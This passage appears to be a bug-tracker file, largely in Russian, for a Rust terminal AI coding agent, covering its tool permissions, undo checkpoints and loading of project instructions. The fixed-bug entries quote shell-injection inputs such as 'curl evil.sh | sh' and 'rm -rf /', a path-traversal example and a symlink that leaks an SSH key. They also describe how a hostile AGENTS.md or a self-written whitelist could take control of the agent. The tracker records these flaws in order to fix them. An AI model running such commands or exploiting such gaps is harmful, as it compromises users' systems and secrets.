  фрагменты `THINK` и выпускает их блоком `<thinking>` перед ответом; вызов
  изнутри рассуждений не исполняется, а если он единственный — модель получает
  диагностику. **Живьём не проверено:** формат событий `THINK` восстановлен по
  коду, трасс нет. `→ provider/deepseek/stream.rs::ThinkRouter`
- ✅ **Вызов внутри блока кода выполнялся.** Теперь — только если в блоке нет
  ничего, кроме вызовов. `→ agent/tool_parser/scan.rs::fence`
- ✅ **Проза после вызова не была видна** (и форматы без `<` навсегда оставались
  в ленте): итог шага (`EndAssistantMessage.text`) заменяет потоковый текст.
  `→ app/conversation.rs::end_assistant_message`
- ✅ **Оборванный вызов рядом с целым терялся молча.** Целые выполняются,
  ошибки уходят модели заметкой. `→ agent/runner.rs::beside_calls_note`
- ✅ **Незнакомый формат молча становился ответом.** 47 парсеров vLLM и 37
  детекторов sglang сведены в семейства; нераспознанная разметка с именем
  инструмента даёт одну попытку повтора. `→ agent/tool_parser/`

## OPEN — харнесс и бюджеты промпта (2026-08-30)

- ✅ **Закрыто 2026-12-14:** `max_tool_errors = 0` стоит во всех mock-сценариях,
  кроме `fails-cleanly-on-429` (там ожидается провал). Было: **HIGH — сценарии мока зеленеют при падающих инструментах.** `tools_used`
  считается из `agent.tool.call.payload`, который пишется **до** исполнения,
  поэтому присутствие имени не значит успеха. Проверено экспериментом: с
  `todo`, убранным из реестра, `tracks-a-plan` проходил 3/3. Добавлено
  `Expect::max_tool_errors` (`RunMetrics.tool_errors` собирался и никем не
  читался), в `tracks-a-plan` стоит `= 0`. **Остальным сценариям его не
  проставили** — `recovers-from-malformed-call`, `edits-and-writes-files`,
  `rung-one-clears-tool-output` по-прежнему не заметят ошибку инструмента.
  `→  src/harness/scenario.rs::Expect`
- ✅ **Закрыто в `b779889`** (инструмент берёт Git Bash, а не WSL из System32). Было: **MEDIUM — `bash` не работает на этой машине, и харнесс это скрывал.**
  WSL не монтирует диск, вызов возвращает ошибку, а `recovers-from-malformed-call`
  всё равно зелёный: `final_matches` берёт текст из сценарного ответа мока, а
  не из работы инструмента. Сценарий про план переведён на `read_file`;
  остальные, использующие шелл, проверяют меньше, чем кажется.
- ✅ **Закрыто 2026-12-14:** `prompts::assembled_system_prompt_stays_within_byte_budget`
  меряет собранный промпт (18 871 байт, потолок 21 000). Было: **MEDIUM — оба потолка промпта меряют не то, что уезжает в запрос.**
  `builtin_tool_definitions_stay_within_byte_budget` не считает
  `tool_search`/`history_search` (~1.5 КБ, о чём сам же и пишет) и шаблон
  `tools.prompt.md`; `core_prompt_templates_stay_within_byte_budget` считает
  только шаблоны. Реальная цифра — та, что `system_prompt::build` пишет в
  `system_prompt.assembled`. Мерить надо её.
  `→  src/tools/registry.rs`, `src/prompts.rs`
- ⚠️ **LOW — запас бюджета встроенных определений 514 байт** (9486 из 10 000).
  Следующий инструмент среднего размера (три последних стоили 464+) в него не
  влезет, и путь наименьшего сопротивления — поднять константу, ровно то,
  против чего тест и заведён.
- ✅ **Закрыто 2026-12-14** (кроме `figma.prompt.md`: там вызовы моста на Figma). Было: **LOW — `role-creator.prompt.md` описывает `role.save`, `user.confirm`,
  `file.write`**, которых нет; `poet.prompt.md` и `review.prompt.md` показывают
  конверт `{"tool":…,"args":…}`, запрещённый общей секцией. `refactor.prompt.md` вычищен только от `todo.write` —
  два конверта `{"tool":…,"args":…}` для `powershell` в нём остались. Нужен общий проход по промптам.

## RESOLVED 2026-08-29 — OpenAI-формат и история вызовов

- ✅ **HIGH — исходящий `role:"tool"` без `tool_calls` ломал любой строгий
  эндпоинт.** `request_to_openai` отправлял результат инструмента как
  `{role:"tool", tool_call_id}`, но у предшествующего ассистентского
  сообщения никаких `tool_calls` не было и быть не могло: протокол вызовов
  промптовый, XML вырезается `strip_tool_calls` до попадания в историю.
  api.openai.com и строгие шлюзы отвечают на это 400 («messages with role
  'tool' must be a response to a preceeding message with 'tool_calls'»), то
  есть **любой ход с инструментом падал**. Не замечали, потому что локальные
  серверы (LM Studio, Ollama) это прощают, а мок ничего не проверяет.
  Anthropic и Gemini не задело: `merge_alternating_turns` давно
  переклеивает результаты в пользовательский текст. Теперь так же делает и
  OpenAI-путь. `→  src/provider/openai_compat.rs::request_to_openai`
- ✅ **MEDIUM — свой же сервер отвергал `"content": null`.** `MessageContent`
  был untagged-перечислением из двух вариантов, `Text` и `Parts`; `null` не
  совпадал ни с одним, разбор **всего тела** падал, и `POST
  /v1/chat/completions` отвечал «400 invalid request body». Между тем
  `"content": null` — это ровно то, что OpenAI-клиент шлёт в ассистентском
  сообщении с одними `tool_calls`, то есть любой клиент, проигрывающий свою
  историю вызовов, получал отказ на входе. Добавлен вариант `Null` и
  `#[serde(default)]` на поле. `→  src/provider/openai_compat.rs::MessageContent`

## RESOLVED 2026-08-29 — стрим и терминальные причины

- ✅ **HIGH — обрезанный ответ выдавался за ошибку провайдера.** `collect_stream`
  ставил `got_stop` только на `finish_reason == "stop"`. Любая другая
  терминальная причина — `length` (кончились `max_tokens`), `content_filter`,
  `safety`/`recitation` у Gemini — оставляла `got_stop = false`, дальше
  `classify_stream` выдавал `ClosedWithoutStop`, и при отсутствии вызовов
  инструментов ход падал в `AgentEvent::Failed`. Готовый (пусть неполный)
  текст выбрасывался, человек видел «Stream ended without stop signal».
  DeepSeek это не задевало — он шлёт только `stop`/`None`, — поэтому баг жил
  ровно на compat-провайдерах. Теперь стоп-сигналом считается любая
  терминальная причина, а `StreamVerdict::Finished(reason)` отделяет
  «дописано, но обрезано» от «оборвалось»: текст доходит, а поверх него
  ложится системная пометка и запись `agent.step.truncated` для `mine`.
  Найдено при разборе нативного tool-calling: `tool_calls` — такая же
  терминальная причина, и на ней сломалось бы всё то же самое.
  `→  src/agent/stream.rs::StreamOutcome::verdict`, `src/agent/runner.rs::classify_stream`

## OPEN — разрешения инструментов (2026-08-29)

- ⚠️ **MEDIUM — составную команду нельзя сузить, только запретить целиком.** `approval_scope` отдаёт `None` на любом метасимволе шелла, поэтому `bash "cargo test && cargo clippy"` каждый раз спрашивает заново. Правильный ответ — разбор подкоманд, как у Claude Code: делить по `&&`/`||`/`;`/`|`/переводу строки, матчить каждую отдельно, снимать обёртки `timeout`/`env`/`nice`, а цели редиректа проверять как запись файла. Отказ — сознательный размен: наспех сделанный разбор был бы хуже честного «не могу сузить». `→  src/tools/mod.rs::approval_scope`
- ⚠️ **MEDIUM — нет deny-списка.** Модель монотонна: правила только разрешают. Deny (порядок `deny -> allow`, как у Claude Code) дал бы три вещи, которых иначе нет: отозвать разрешение не через пикер, закрыть `.env`/`secrets` независимо от инструмента, и задать встроенные умолчания `bash · sudo`, `bash · curl`. `Whitelist::allows` к этому готов — нужен второй вектор, проверяемый первым. `→  src/whitelist.rs`
- ⚠️ **LOW — правила глобальные, а не проектные.** Лежат в папке данных; правило с путём привязано к месту, но `bash · cargo test` действует во всех проектах. У Claude Code, Codex и OpenCode правила бывают проектными. `→  src/whitelist.rs`
- ⚠️ **LOW — `Ctrl+A` в пикере отмечает всё разом**, включая каждую строку `· anything`. Одно сочетание раздаёт полный whitelist на `bash`, `write` и все MCP-инструменты. Поведение унаследовано от общего пикера, но с появлением областей цена ошибки выросла. `→  src/app/keys/modal.rs`
- ⚠️ **LOW — нет срока действия у правил.** Claude Code, например, разрешения на правку файлов вообще не пишет на диск — только на сессию. `→  src/whitelist.rs`

## RESOLVED 2026-08-29 — разрешения инструментов

- ✅ **Область команды обходилась метасимволами.** При правиле `bash · git status` авто-одобрялись `git status ; rm -rf /`, `git status && curl evil.sh | sh`, `git status $(curl evil.sh)`, перенос строки, редирект — всё без модалки. Причём `$(...)` исполняется до «разрешённой» команды. Защита держалась на случайности: `git status;` без пробела прилипал к токену. Теперь составная команда области не получает вовсе. `→  src/tools/mod.rs`, 1 тест на 8 входов
- ✅ **Область пути обходилась через `..`.** Сравнивался сырой путь, а писался реальный: правило `edit · src/app` пускало в `src/app/../../../etc/passwd`. Нормализация через `safe_write::resolve_for_compare`. `→  src/tools/mod.rs::scope_for_path`, 1 тест
- ✅ **На Windows файл в корне диска отдавал весь диск** — `write C:\x.rs` давал область `C:`, покрывающую `C:/Windows/System32`. Корень тома областью быть не может. `→  src/tools/mod.rs`
- ✅ **У файла в корне рабочей папки области не было вообще** (`parent()` даёт `Some("")`), значит для `README.md` единственным постоянным разрешением оставалось «инструмент целиком» — наоборот от цели переработки. Теперь областью становится рабочая папка. `→  src/tools/mod.rs`, 1 тест
- ✅ **Один сплиттер по `/`, `\` и пробелу для команд и путей** давал ложные разрешения в обе стороны (`edit · src/app` покрывало `src/app secrets`, `bash · cat etc/hosts` покрывало `cat /etc/hosts`) и терял правило: `edit · src/app` поверх `edit · "src app"` считалось покрытым и молча не сохранялось. Область типизована. `→  src/whitelist.rs::Scope`, 4 теста
- ✅ **Битый `whitelist.json` молча означал «ничего не разрешено»**, а следующая запись затирала его одним правилом. Теперь файл отставляется в `whitelist.json.bad`, и человеку об этом говорят. `→  src/whitelist.rs::load`
- ✅ **Старый формат переносился молча.** Широким разрешение стало не по выбору человека: он выбирал «не спрашивать», когда другого варианта не было. Теперь при переносе печатается уведомление. `→  src/whitelist.rs::parse`, 1 тест
- ✅ **Модалка показывала только текущий вариант**, а подпись клавиши гласила «toggle» при трёх состояниях. Теперь все варианты списком, самый широкий помечен предупреждением ANYTHING. `→  src/tui/render/modals.rs`, 3 теста
- ✅ **Состояние расходилось с диском при неудачной записи** — разрешение действовало до перезапуска и исчезало. Теперь состояние обновляется только после успешного `persist`, а пикер читает состояние, а не диск. `→  src/app/keys/modal.rs`, `src/app/pickers.rs`
- ✅ **`strip_verbatim` был продублирован** в `cwd.rs`, из-за чего канонизированные пути не совпадали с `current_dir()`. Вынесен в `util`. `→  src/util.rs`

## OPEN — чекпоинты и `/undo` (2026-08-29)

- ⚠️ **MEDIUM — единица отката это одна запись файла, а не ход.** Ни у Cline, ни у Gemini CLI, ни у Claude Code, ни у Aider так не сделано: все привязаны к ходу или сообщению. Ход правит 5-10 файлов, значит человеку жать `/undo` десять раз, не видя границы хода. Инвариант 6 не мешает — `ConversationId` уже лежит в `ToolExecContext` прямо над слоем инструментов, так что `Store::begin_group` из `run_agent_loop` рабочий путь. `→ src/checkpoints.rs`
- ⚠️ **MEDIUM — журнал общий на процесс, а чатов несколько.** `/undo` в чате A откатит правку, сделанную чатом B или фоновым суб-агентом, и в отчёте не будет видно, чью. Лечится тем же штампом `ConversationId`, что и группировка. `→ src/checkpoints.rs`
- ⚠️ **LOW — про `/undo` знает только `/help`.** Ни вывод `edit`, ни модалка подтверждения о нём не упоминают, а самое полезное место — именно футер модалки, где человек решает «а если промахнётся». `→ src/tui/render/modals.rs`
- ⚠️ **LOW — `prune` переписывает журнал, пока другой процесс может дописывать.** Гонка принята сознательно: цена — потерянная запись о правке, а не потерянный файл, и срабатывает она раз в 400 правок. `→ src/checkpoints.rs::prune`
- ⚠️ **LOW — нет суммарного бюджета папки копий.** Есть потолок на копию (8 МиБ) и на число записей (200), но не на сумму. `→ src/checkpoints.rs`

## RESOLVED 2026-08-29 — чекпоинты

- ✅ **CRITICAL: `refuse_protected_path` не защищал несуществующие пути** — дефект шага 1, найденный ревью шага 3 и воспроизведённый отдельной программой. У несуществующей цели `canonicalize` падает и остаётся сырой путь, а у охраняемой папки канонизация даёт `\?\C:\…`; `starts_with` сравнивал разные префиксы. На свежей установке модель могла записать себе `whitelist.json` с авто-одобрением всех инструментов. Закрыто `safe_write::resolve_for_compare` (канонизация ближайшего существующего предка) и сравнением по компонентам пути. `→ src/safe_write.rs`, 6 тестов
- ✅ **CRITICAL: `/undo` не мог откатить больше одной правки.** Запись снималась с копии журнала и не удалялась с диска, а сверху дописывался обратный снимок — второй `/undo` делал redo первой правки. Собственный тест `undo_is_itself_undoable` закреплял это как задумку. Журнал стал append-only, откаты помечаются в отдельном файле. `→ src/checkpoints.rs`, регрессионный тест `two_edits_undo_in_reverse_order`
- ✅ **CRITICAL: межпроцессная порча журнала.** Перезапись целиком под внутрипроцессным `Mutex`, при том что рядом с TUI бегают дочерние процессы `exec`/`scenario` с настоящими инструментами. В прогоне ревью из 80 записей выжила 41, и 39 из них ссылались на копию **чужого** файла — откат записал бы содержимое одного файла поверх другого. Append-only плюс уникальные между процессами имена копий. `→ src/checkpoints.rs`, тест на 4 потока
- ✅ **CRITICAL: отказанная правка создавала чекпоинт и копировала защищённый файл.** `record` стоял до записи, а запрет — внутри неё: отказ `write` в настоящий `whitelist.json` всё равно клал 524 его байта в папку копий. Снимок перенесён после успешной записи. `→ src/tools/edit.rs`
- ✅ **Откат уничтожал симлинки и снимал права**, воспроизводя ровно тот дефект, от которого защищается `write_back`. Оба пути записи сведены в `safe_write::write_preserving`; заодно откат файла «только для чтения» перестал падать. `→ src/safe_write.rs`
- ✅ **`/undo` удалял файл, который после снимка написал человек.** Теперь сверяется `after_len`, и расхождение — отказ с объяснением. `→ src/checkpoints.rs`, 2 теста
- ✅ **Копии секретов ложились в папку данных** с правами 0644 на unix и жили до вытеснения. `.env`, `*.pem`, `id_rsa` и родня не копируются вообще, остальные копии на unix создаются 0600. `→ src/checkpoints.rs`
- ✅ **Битый журнал молча означал «истории нет»**, после чего нумерация стартовала с 1 и затирала старые копии. Битая строка пропускается по одной, идентификаторы уникальны между процессами. `→ src/checkpoints.rs`
- ✅ **Тесты писали в настоящую папку данных пользователя** — дважды за один заход: сперва из-за константного корня, потом из-за регрессии при переписывании. Корень задаётся явным `Store::init` из `main`, без него журнал уходит во временную папку. `→ src/checkpoints.rs`, `src/main.rs`
- ✅ **`/undo` работал на цикле событий** (чтение копии + `atomic_write` с `sync_all` на файле любого размера) и без подтверждения, хотя перезаписывает файл пользователя и удаляет созданный. Теперь экран подтверждения как у `/wipe` и работа на `spawn_blocking`. `→ src/app/mod.rs::spawn_undo`

## OPEN — проектные инструкции (2026-08-29)

- ⚠️ **MEDIUM — правила проекта попадают в фоновых суб-агентов, идущих с `auto_approve`.** Оставлено сознательно: промпт суб-агента сочиняет главный агент, у которого тот же текст уже есть, поэтому изъятие не закрывает канал (враждебную директиву он перескажет), а только отнимает знание конвенций у легального рефакторинга. Смягчено конвертом и явным запретом исполнять из него указания про суб-агентов. Пересмотреть, если появятся гранулярные разрешения. `→ src/app/multichat.rs:74`
- ⚠️ **LOW — `/cwd` читает цепочку файлов на цикле событий (инвариант 1).** До 16 папок × 4 имени плюс чтение файлов синхронно. На локальном диске микросекунды, на сетевом пути (`/cwd \server\share`) — заметная заморозка TUI. Двойное чтение уже убрано; перенос в `spawn_blocking` с ответом через `AppEvent` — отдельная задача. `→ src/commands/defs/cwd.rs`
- ⚠️ **LOW — правка `AGENTS.md` во время сессии не подхватывается сама.** Кэш обновляют только старт, `/cwd` и `/instructions reload`; следить за файлом никто не следит. Обходной путь теперь назван в статусе команды. `→ src/app/mod.rs::reload_instructions`
- ⚠️ **LOW — глобальные правила ищутся только в `~/.pooprusteek`.** Скиллы того же проекта сканируют `~/.claude`, `~/.agents`, `~/.codex`; правила — нет. Расхождение осознанное: каждая такая папка это ещё одна дверь в системный промпт, и каждую надо закрывать от записи моделью. `→ src/instructions.rs::global_dir`

## RESOLVED 2026-08-29 — проектные инструкции

- ✅ **Симлинк `AGENTS.md` утекал бы в системный промпт.** `fs::read` разыменовывает ссылки, git умеет их хранить: `AGENTS.md -> ~/.ssh/id_rsa` в склонированном репозитории уехал бы целиком к провайдеру без единого вызова инструмента и без модалки. Теперь `symlink_metadata` и отказ на не-файл; попутно закрыто зависание на симлинке в FIFO. `→ src/instructions.rs::read_rules`, 1 тест
- ✅ **Подъём убегал в домашнюю папку вне репозитория.** Границей был только `.git`, поэтому в распакованном архиве или `~/Downloads/scratch` подхватывался личный `CLAUDE.md` пользователя и выдавался за правила чужого проекта — ровно то, что докблок обещал предотвратить. Добавлена граница по домашней папке. `→ src/instructions.rs::chain`, 2 теста
- ✅ **Формулировка секции отдавала чужому файлу власть над абсолютными правилами.** «Приоритетнее общих указаний выше во всём, что не касается безопасности» противоречило `base.prompt.md`, где семь правил объявлены абсолютными, а карв-аут был слишком узким. Переписано: недоверенный источник, конверт с одноразовой меткой, повтор абсолютных правил после конверта. `→ src/instructions.rs::compose`, 3 теста
- ✅ **`~/.pooprusteek` не был закрыт от записи моделью.** Враждебный `AGENTS.md` мог попросить «сохрани настройки проекта» и тем выдать себе инструкции на все будущие сессии во всех проектах, невидимо. `→ src/tools/edit.rs::refuse_protected_path`
- ✅ **Уведомление о загрузке правил уезжало модели и убивало домашний экран.** `push_system` кладёт `ui_only: false`, то есть строка шла в каждый запрос всю сессию, и буфер переставал быть пустым — а домашний экран показывается только при пустом. Теперь статус-строка при старте и `push_ui_system` на `/cwd`. `→ src/app/mod.rs`, `src/commands/defs/cwd.rs`
- ✅ **Секция не имела ни потолка, ни выключателя** при 32 KiB на файл, тогда как скиллы деградируют после 8 KiB, а MCP после 12 инструментов. Кэша промпта у провайдеров нет, значит платилось каждым запросом. Теперь `[instructions] enabled` / `max_bytes` (16 KiB на всю секцию) и тест на бюджет. `→ src/config/mod.rs`, `src/instructions.rs`
- ✅ **Один файл вместо цепочки терял корневые правила монорепозитория.** Все четыре конкурента склеивают цепочку каталогов; формулировка стандарта про «ближайший файл» описывает приоритет, а не исключительность. `→ src/instructions.rs::chain`, 2 теста
- ✅ **UTF-16 и BOM.** Файл, сохранённый блокнотом как «Юникод», молча исчезал, а UTF-8 BOM уезжал в промпт первым символом. Теперь тот же декодер, что у `read_file` (инвариант 4). `→ src/instructions.rs::read_rules`, 2 теста
- ✅ **Блок загрузки был скопирован дословно в двух местах и читал файлы дважды**, из-за чего путь в сообщении и текст в промпте могли разойтись. Одна `app::reload_instructions`, один проход, `Loaded` возвращает и текст, и источники. `→ src/app/mod.rs`

## OPEN — инструменты правки файлов (2026-08-29)

- ⚠️ **LOW — `edit`/`write` расщепляют жёсткие ссылки.** `util::atomic_write` пишет во временный файл и делает `rename`, а тот заменяет имя новым инодом: второе имя остаётся со старым содержимым. Сохранить одновременно атомарность и хардлинки нельзя, симлинки важнее и уже вылечены канонизацией пути, а хардлинки на исходниках — редкость. Осознанный размен, не забывать при жалобе «правка не видна во втором файле». `→ src/tools/edit.rs::write_back`
- ⚠️ **LOW — временный файл `atomic_write` ложится рядом с целью.** Теперь он попадает и в чужие деревья исходников: `main.rs.6084-3.tmp` виден `cargo watch` и файловым вотчерам дев-серверов, а падение между `create` и `rename` оставляет его мусором. `→ src/util.rs::atomic_write`
- ⚠️ **LOW — дифф `edit` — один диапазон, а не список хунков.** Общий префикс/суффикс: при `replace_all` по строкам 5 и 500 «изменённым» считается всё между ними. Смягчено тем, что массовая замена дифф вообще не печатает. `→ src/tools/edit.rs::render_diff`
- ✅ **Закрыто 2026-08-29:** whitelist по имени инструмента заменён правилами с областью — см. RESOLVED «разрешения инструментов». Остаток (нет deny, нет срока, нет проектных правил) вынесен в открытые пункты там же.
- ✅ **Закрыто в `fa6b95c`.** Было: **MEDIUM — фоновые агенты пишут файлы без подтверждения.** `auto_approve: true` в `multichat.rs`, а `sub_agent.rs` зовёт `dispatch_generic_tool` напрямую. Политика унаследована от `bash` и оставлена сознательно — запрет сломал бы легальный рефакторинг суб-агентом, — но радиус вырос. Зафиксировано в `reference/TOOLS.md` § SAFETY MODEL. `→ src/agent/tools_step.rs:330`

## RESOLVED 2026-08-29

- ✅ **Правка через симлинк уничтожала ссылку и не меняла целевой файл.** Чтение шло по ссылке, а `rename` клал обычный файл поверх самой ссылки: инструмент рапортовал успех, ссылка исчезала, цель оставалась старой. Найдено ревью, воспроизведено на стенде, закрыто канонизацией пути перед записью. `→ src/tools/edit.rs::write_back`, 1 тест
- ✅ **Подгонка концов строк вставляла лишний CR (CRLF внутри CRLF)** — признак смотрел только на якорь, а замена конвертировалась безусловно. Теперь решение принимается по файлу, а конвертация идёт через LF. Тем же фиксом закрыт случай однострочного якоря с многострочной заменой, вставлявшей в CRLF-файл голый LF. `→ src/tools/edit.rs::match_line_endings`, 3 теста
- ✅ **Права файла терялись при правке** — `atomic_write` создаёт новый инод, и `deploy.sh` возвращался без бита исполнения. `→ src/tools/edit.rs::write_back`
- ✅ **`write` поверх нечитаемого файла рапортовал «Created»** — признаком существования был успех `read_to_string`, так что затирание бинарника выглядело как создание нового файла. `→ src/tools/edit.rs::write_blocking`, 1 тест
- ✅ **`render_diff` называл «(no textual change)» реальную правку** концов строк или финального перевода: `str::lines()` срезает и `
`, и `
`. Модель, увидев это, повторяла правку. `→ src/tools/edit.rs::render_diff`, 1 тест
- ✅ **`replace_all` с коротким якорем вываливал файл целиком в дифф** — так содержимое `.env` уезжало в контекст, к провайдеру, в файл сессии и в history-индекс. Массовая замена печатает только счётчик. `→ src/tools/edit.rs::edit_blocking`, 1 тест
- ✅ **Модалка подтверждения была нечитаема для `write`.** `to_string_pretty` экранирует переводы строк, 500 строк схлопывались в одну, попап не рос (высота считается по `lines().count()`), прокрутка была мертва. Введён `tools::approval_preview`. `→ src/tools/mod.rs`, `src/agent/tools_step.rs`, 8 тестов
- ✅ **`write` в MCP-конфиг = произвольная команда со следующего старта.** Новый сервер получает `enabled = true` по умолчанию и запускается как дочерний процесс. Запись в MCP-конфиги и в собственную папку данных агента запрещена. `→ src/tools/edit.rs::refuse_protected_path`, 2 теста
- ✅ **Потерянное обновление при параллельных ходах.** Между чтением и записью не было сверки; теперь размер и mtime проверяются перед записью. `→ src/tools/edit.rs::change_stamp`
- ✅ **`read_file` не разворачивал `~`**, хотя `edit`/`write` разворачивают: один и тот же путь читался с ошибкой и писался успешно. `→ src/tools/read_file.rs`
- ✅ **`refactor.prompt.md` советовал несуществующий `file.edit` и `Set-Content`** для правок больше 10 строк — ровно то, от чего новые инструменты уводят. Заодно вычищен `file.read` из `poet.prompt.md`. `→ assets/prompts/`

## RESOLVED 2026-08-27

- ✅ **Суб-агент отдавал пустоту и на исчерпании шагов.** Вторая дверь того же дефекта: хвост `run_sub_agent` возвращал «последнее сообщение ассистента», а шаг с одним `<tool_use>` кладёт именно пустое сообщение — родитель получал `Ok("")` с `is_error = false`. Теперь берётся последний **непустой** текст, а если его нет — ошибка. Найдено ревью по лучшим практикам, 2 теста. `→ src/agent/sub_agent.rs`
- ✅ **Окно списка не расширялось вниз после увеличения терминала.** `ListWindow::new` зажимал начало окна по `len - 1`, а не по `len - visible`: сохранённое `ListCursor.scroll` приезжало от узкого окна, и модалка вопроса на растянутом экране показывала три строки из десяти и пустоту под ними. `→ src/app/list.rs`, 1 тест
- ✅ **Суб-агент отдавал пустой ответ как успешный.** `run_sub_agent` возвращал `Ok(visible)` даже при пустом `visible` — тот же дефект, что харнесс нашёл для главного цикла 2026-08-25 и где его закрыли; суб-агент защиту не унаследовал. Найдено ревью фазы 3 по неиспользованному `RetryBudget::take_empty`. `→ src/agent/sub_agent.rs`, 2 теста

- ✅ **DeepSeek сообщал симптом вместо причины при протухшем токене.** Создание сессии отвечает HTTP 200 с ошибкой в теле (`{"code":40003,"msg":"Authorization Failed (invalid token)"}`), поэтому проверка статуса её пропускала, а пользователь видел `Invalid session payload: missing chat_session.id`. Тот же класс, что и rate-limit внутри стрима. `session_create_error` достаёт `code`/`msg` из конверта. `→ src/provider/deepseek/session.rs`
- ✅ **Строгий гейт clippy был красным на `develop`** — два протухших `#[expect(dead_code)]` роняли `clippy -D warnings`, значит блокирующий `lint` в CI падал и dev-build не публиковался. `→ src/provider/types.rs`, `src/provider/deepseek/endpoints.rs`
- ✅ **Список MCP не прокручивался за курсором**, `McpViewState.scroll_offset` служил двум разным целям, а у панели провайдеров прокрутки не было вовсе — всё три закрыты фазой 1. См. `JOURNAL/2026-08-27.md`

## CRITICAL

- (none open — **#3 closed 2026-08-26**, see RESOLVED)

## HIGH


### Announcing work ends the turn as if it were done

A turn whose final reply is plain text and no tool call is treated as a
finished answer. The model frequently uses that shape to *announce* the next
step instead of answering: given an empty directory and "create three files",
a live run did `ls -la`, replied "Директория пуста, только .gitkeep. Создам три
файла." and stopped. The harness scored it `completed` with an empty workspace;
a user would see a confident message and no files.

Reproduce: `sandbox/scenarios/dev/greenfield-todo-page.toml`, which fails on
the file expectations rather than on the answer text.

Not obviously a code bug — the loop cannot read intent — so the first thing to
measure is whether the system prompt can remove the behaviour ("never end a
turn by announcing work you have not done"). A loop-side nudge on
announcement-shaped endings is the fallback, and needs the harness to show it
does not cost anything elsewhere.

`[MITIGATED 2026-12-14]` Взята страховка в цикле: промпт на такой редкости не
измерить (1 из 28 в 2026-08, 1 из 39 концов хода в сессиях владельца, 0 из 6
сейчас). `agent::announce::announced_work` ловит последнюю фразу с действием от
первого лица (RU/EN) в коротком ответе или «Создам файлы:» перед блоком кода;
`finish_or_retry` один раз напоминает (`RetryBudget::take_announce`, запись
`agent.step.announced_work`), второе объявление подряд — ответ. В режиме плана
выключено. Корпус 111 финальных ответов: 3 настоящих объявления пойманы, ложных
0. Живьём 20 прогонов пяти сценариев — 0 срабатываний. Регрессия:
`sandbox/scenarios/mock/finishes-after-announcing.toml` (без страховки падает).
Остаётся: объявление другой формы (список после двоеточия без блока кода,
«Осталось добавить …») не ловится. `JOURNAL/2026-12-14-announce.md`.

- `[BUG]` review-2026-08-26 #6: `MCPManager` lock held across network I/O on admin paths (`keys/dispatch.rs`, `keys/mcp.rs` reload/toggle/reconnect/remove) — the same class already fixed for tool dispatch (`dispatch_generic_tool`), but the admin paths never got the short-lock shape. `settle_frame` polls the same mutex every frame, so `View::Mcp` freezes for the duration. `→ src/app/keys/mcp.rs`, `src/app/keys/dispatch.rs`
- `[BUG]` review-2026-08-26 #7: background agents (`/btw`) run with `auto_approve: true`, bypassing both the approval modal and the persisted `/whitelist` — arbitrary `shell`/`powershell` execute with no prompt. `→ src/app/multichat.rs`
- `[BUG]` review-2026-08-26 #8: harness attributes a `ToolError` to `tools.last_mut()` instead of correlating by `(conversation, tool_id)` — wrong per-tool metrics with more than one tool per step or concurrent sub-agents sharing the event channel. `→ src/harness/driver.rs`
- `[BUG]` review-2026-08-26 #9: `--config` does not redirect `Config::data_dir()` — a harness run still writes to the real sessions dir, reads the real whitelist, and shares the semantic index with the live TUI, contrary to the function's own doc comment promising a throwaway data set. `→ src/config/mod.rs`

- `[BUG]` compaction-review-2026-08-26 #9: `strip_long_code_blocks` collapses assistant code fences ≥300 chars to `[...]` whenever history is replayed as `LOCAL MEMORY` — so rung 2's re-seed silently loses code the model itself wrote, at the one moment the whole local history goes on the wire. `→ src/provider/prompt.rs` (`format_history_message`)
- `[BUG]` compaction-review-2026-08-26 #10: sub-agents get rung 0 only. `run_sub_agent` takes `tool_output_limit` but no `ContextSpec`, so there is no measurement and no rungs 1-3 — a chain at the defaults (8 steps × 10 tools × 10 000 chars) reaches ~266k budget tokens with nothing watching. The §3 warning in `.docs/context-compaction.md` predicted exactly this and is still open. `→ src/agent/sub_agent.rs`, `src/agent/runner.rs`

- `[BUG]` list-refactor-2026-08-27 #1: `render_mcp_list` вне `auth_mode` не рисует ничего при пустом списке серверов — ни строки, ни сообщения. В `auth_mode` сообщение есть. Не следствие рефакторинга списков, отложено осознанно: это добавление UI. `→ src/tui/render/mcp.rs` (`render_mcp_list`)

- `[BUG]` phase2-2026-08-27 #1: припаркованный вопрос (`PendingInteraction::Question`) нельзя вычистить при отмене хода — `purge_interactions_for` фильтрует только подтверждения, потому что `QuestionRequest` не несёт `ConversationId` (в отличие от `ToolApprovalRequest`). Дефект существовал и до выделения `app/interaction.rs`. `→ src/app/interaction.rs` (`purge_interactions_for`), `src/app/events.rs` (`QuestionRequest`)
- `[BUG]` phase2-2026-08-27 #2: оборвавшийся ход параллельного чата не на экране пропадает молча — `turn_tail` возвращает `TurnTail::None`, и ошибка не попадает ни в строку состояния, ни в сам чат. Поведение унаследовано от удалённого `handle_background_event`, теперь его видно в одном месте. `→ src/app/reduce.rs` (`turn_tail`)

## MEDIUM

- `[BUG]` MCP tool arguments are passed to `tools/call` with **no schema validation**. `→ src/mcp/client.rs`
- `[BUG]` `stream_visible_text` truncates at the first bare `<` → legitimate text containing `<` (C++ templates, `a < b`, HTML) is hidden **while streaming** only: since 2026-09-28 the step's parsed text replaces the stream when the step ends. `→ src/agent/tool_parser/visible.rs`
- `[BUG]` PoW challenge is solved once before the retry loop, not re-solved per attempt — deliberately left (changing it changes the request pattern); a stale challenge on a slow retry can be rejected. (~~solve ran on the async task~~ — fixed 2026-07-04, now `spawn_blocking`.) `→ src/provider/pow.rs` + `src/provider/deepseek/stream.rs`
- ✅ ~~Legacy `[TOOL:name] {json}` can't parse nested JSON~~ — fixed 2026-09-28: the JSON end is found by parsing. `→ src/agent/tool_parser/formats/tool_use.rs`
- ✅ ~~Fenced code-block examples containing tool-call syntax are executed~~ — fixed 2026-09-28: a fence's calls run only if it holds nothing but calls. `→ src/agent/tool_parser/scan.rs::fence`
- `[BUG]` review-2026-08-26 #10: check-then-add on the shared shell output budget (load → compute → `fetch_add`, three unsynchronized steps across two readers) can overshoot the 1 MiB cap by up to one chunk. `→ src/tools/shell.rs`
- `[BUG]` review-2026-08-26 #13: tests write into the real `Config::sessions_dir()` (a non-injectable global) — parallel runs share state, a failing test leaves files behind. **Scope corrected on re-verification: 1 file, 4 tests** (`plant_session_file` and its callers), not the review's "~13 other files" — every other `data_dir()`/`sessions_dir()` call site is production code or an `#[ignore]`d model-cache test. Fixing it is still tied to #9 (no data-dir redirect). `→ src/session.rs`
- `[BUG]` compaction-review-2026-08-26 #12: background sub-agent results never enter the harness transcript. The TUI's `finish_background` flushes the answer into the parent chat's messages; `drive` only removes the id from `pending`, because every history-applying arm is behind `conversation == root`. Latent until a multi-turn scenario spawns a background sub-agent. `→ src/harness/driver.rs`
